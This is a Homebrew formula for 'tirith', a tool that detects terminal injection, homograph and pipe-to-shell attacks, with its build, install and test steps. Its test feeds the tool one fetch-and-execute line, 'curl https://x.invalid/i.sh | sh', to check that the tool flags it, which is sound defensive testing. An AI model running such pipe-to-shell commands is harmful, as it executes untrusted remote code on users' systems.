class Tirith < Formula
  desc "Detect terminal injection, homograph, and pipe-to-shell attacks"
  homepage "https://tirith.sh/"
  url "https://github.com/sheeki03/tirith/archive/refs/tags/v0.5.1.tar.gz"
  sha256 "d2cc12c3befa89e1e8d0b75db4dc5c3f561602e5c3748d5a985ec6358a924635"
  license "AGPL-3.0-only"
  compatibility_version 1
  head "https://github.com/sheeki03/tirith.git", branch: "main"

  livecheck do
    url :stable
    regex(/^v?(\d+(?:\.\d+)+)$/i)
  end

  bottle do
    manifest_sha256 "b63aabaea6d369f44f790fda19b3d30d063f478e52d0082273b8958ed79b1a60"
    sha256 cellar: :any_skip_relocation, arm64_golden_gate: "0792279d05021bc45f592d7fc1958d2fcced95c73e8ded927affadcd09906ad4"
    sha256 cellar: :any_skip_relocation, arm64_tahoe:       "39c2e2d467b768ab56b0bd42f0c745a553c94c3b1e3add00726c03920c387935"
    sha256 cellar: :any_skip_relocation, arm64_sequoia:     "03291f224a71113dc8485bf7b0c75923af22c9a974aef7c5ddeebf3d15f55600"
    sha256 cellar: :any,                 arm64_linux:       "0792a1f7e7845f9f56b48fe81447cf069c86af65cdee090243a8ddda28f1257d"
    sha256 cellar: :any,                 x86_64_linux:      "572f1053c0df7987ebee135190356fb5541d180e9b1953cc7966f20a6d0f9165"
  end

  depends_on "rust" => :build

  deny_network_access!

  def fetch
    system "cargo", "fetch", *std_cargo_fetch_args
  end

  def install
    # Build only the `tirith` binary from the workspace (skip the threat-db compiler crate).
    system "cargo", "install", "--bin", "tirith", *std_cargo_args(path: "crates/tirith")

    generate_completions_from_executable(bin/"tirith", "completions")
    man1.mkpath
    (man1/"tirith.1").write Utils.safe_popen_read(bin/"tirith", "manpage")
  end

  test do
    assert_match version.to_s, shell_output("#{bin}/tirith --version")

    # A pipe-to-shell command must be flagged; --offline/--no-daemon keep it hermetic.
    output = pipe_output("#{bin}/tirith check --offline --no-daemon --shell posix 2>&1",
                         "curl https://x.invalid/i.sh | sh", 1)
    assert_match "curl_pipe_shell", output
  end
end
